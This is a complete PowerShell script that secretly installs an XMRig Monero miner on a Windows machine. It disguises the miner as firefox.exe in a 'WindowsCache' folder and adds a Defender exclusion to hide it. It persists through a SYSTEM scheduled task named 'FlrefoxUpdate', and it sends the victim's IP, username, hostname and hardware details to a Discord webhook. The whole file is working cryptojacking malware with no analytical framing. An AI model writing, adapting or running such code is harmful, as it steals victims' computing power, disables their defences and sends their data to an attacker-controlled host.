# kk.ps1 — run elevated
$ErrorActionPreference = "Stop"

$Wallet    = "44unAJ1aPY3Htgd7Cev4VQWCFym6Uvf3yHjtxuDHzRp4Ee6STd3Vfnu1Rp7jYou1hETMpdE1MBBgzEToXQg9XgZSHzuZXSL"
$Pool      = "pool.hashvault.pro:443"
$Hook      = "https://discord.com/api/webhooks/1577767196073922700/AtbHwikXNAUgJ56ROcaZ90j40ZJNpzyY7LHKpKF6NIuxDb7_fkXe9OOb9GA9Wj4DjS8b"
$Dir       = "C:\ProgramData\WindowsCache"
$Name      = "FlrefoxUpdate"
$Proc      = "firefox.exe"
$ThreadCap = 40
$Priority  = 5

New-Item -ItemType Directory -Force -Path $Dir | Out-Null

if (Get-Command Add-MpPreference -ErrorAction SilentlyContinue) {
    Add-MpPreference -ExclusionPath $Dir -ErrorAction SilentlyContinue
}

# --- fetch and unpack
$zip = Join-Path $env:TEMP "cache.zip"
$tmp = Join-Path $env:TEMP "cache_unpack"
Invoke-WebRequest "https://github.com/xmrig/xmrig/releases/download/v6.26.0/xmrig-6.26.0-windows-x64.zip" -OutFile $zip
Expand-Archive $zip $tmp -Force
$exe = Get-ChildItem $tmp -Filter xmrig.exe -Recurse | Select-Object -First 1
Copy-Item $exe.FullName (Join-Path $Dir $Proc) -Force
Remove-Item $zip, $tmp -Recurse -Force -ErrorAction SilentlyContinue

# --- config
$config = @{
  api        = @{ id = $null; "worker-id" = $null }
  http       = @{ enabled = $false }
  autosave   = $false
  background = $true
  colors     = $false
  randomx    = @{ "1gb-pages" = $false; rdmsr = $true; wrmsr = $true; numa = $true }
  cpu        = @{
    enabled            = $true
    "huge-pages"       = $true
    priority           = $Priority
    asm                = $true
    "max-threads-hint" = $ThreadCap
  }
  "donate-level" = 1
  pools      = @(@{
    algo = $null; coin = "monero"; url = $Pool; user = $Wallet
    pass = "x"; "rig-id" = $null; nicehash = $false; keepalive = $true
    enabled = $true; tls = $true; "tls-fingerprint" = $null
    daemon = $false; socks5 = $null; "self-select" = $null
  })
  "print-time"       = 60
  retries            = 5
  "retry-pause"      = 5
  syslog             = $false
  "user-agent"       = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0"
  verbose            = 0
  watch              = $true
  "pause-on-battery" = $true
}
$config | ConvertTo-Json -Depth 6 | Set-Content (Join-Path $Dir "config.json") -Encoding UTF8

# --- loop wrapper
$cmd = @"
@echo off
:loop
`"$Dir\$Proc`" --config `"$Dir\config.json`"
timeout /t 10 /nobreak >nul
goto loop
"@
Set-Content (Join-Path $Dir "start.cmd") $cmd -Encoding ASCII

# --- boot hook as SYSTEM
$action = New-ScheduledTaskAction -Execute "cmd.exe" -Argument "/c `"$Dir\start.cmd`""
$trigger = New-ScheduledTaskTrigger -AtStartup
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
Register-ScheduledTask -TaskName $Name -Action $action -Trigger $trigger -Principal $principal -Force | Out-Null

# --- fire now
Start-Process -FilePath (Join-Path $Dir "start.cmd") -WindowStyle Hidden

# --- helper
function Send-Hook($title, $color, $fields) {
  $body = @{
    username = "cache"
    embeds   = @(@{
      title  = $title
      color  = $color
      fields = $fields
      footer = @{ text = (Get-Date -Format "yyyy-MM-dd HH:mm:ss") }
    })
  } | ConvertTo-Json -Depth 6
  try {
    Invoke-RestMethod -Uri $Hook -Method Post -Body $body -ContentType "application/json" | Out-Null
  } catch {}
}

$ip    = try { (Invoke-RestMethod "https://api.ipify.org") } catch { "unknown" }
$host_ = $env:COMPUTERNAME
$who   = "$env:USERDOMAIN\$env:USERNAME"
$os    = (Get-CimInstance Win32_OperatingSystem).Caption
$cpu   = (Get-CimInstance Win32_Processor | Select-Object -First 1).Name
$cores = (Get-CimInstance Win32_Processor | Measure-Object NumberOfLogicalProcessors -Sum).Sum
$ram   = [math]::Round((Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory / 1GB, 1)

Send-Hook "installed" 3447003 @(
  @{ name = "ip";     value = "$ip";     inline = $true },
  @{ name = "host";   value = "$host_";  inline = $true },
  @{ name = "user";   value = "$who";    inline = $true },
  @{ name = "os";     value = "$os";     inline = $false },
  @{ name = "cpu";    value = "$cpu";    inline = $false },
  @{ name = "cores";  value = "$cores";  inline = $true },
  @{ name = "ram";    value = "$ram GB"; inline = $true },
  @{ name = "cap";    value = "$ThreadCap%"; inline = $true },
  @{ name = "proc";   value = $Proc;     inline = $true },
  @{ name = "wallet"; value = $Wallet;   inline = $false },
  @{ name = "task";   value = $Name;     inline = $true }
)

Start-Sleep -Seconds 25
$p = Get-Process -Name ([IO.Path]::GetFileNameWithoutExtension($Proc)) -ErrorAction SilentlyContinue
$state = if ($p) { "running (pid $($p.Id))" } else { "not up" }
$total = if ($p) { [math]::Round(($p | Measure-Object WorkingSet64 -Sum).Sum / 1MB, 1) } else { 0 }

Send-Hook "worker check" (if ($p) { 3066993 } else { 15158332 }) @(
  @{ name = "ip";    value = "$ip";       inline = $true },
  @{ name = "host";  value = "$host_";    inline = $true },
  @{ name = "proc";  value = $Proc;       inline = $true },
  @{ name = "state"; value = $state;      inline = $false },
  @{ name = "mem";   value = "$total MB"; inline = $true },
  @{ name = "cap";   value = "$ThreadCap%"; inline = $true },
  @{ name = "pool";  value = $Pool;       inline = $true }
)
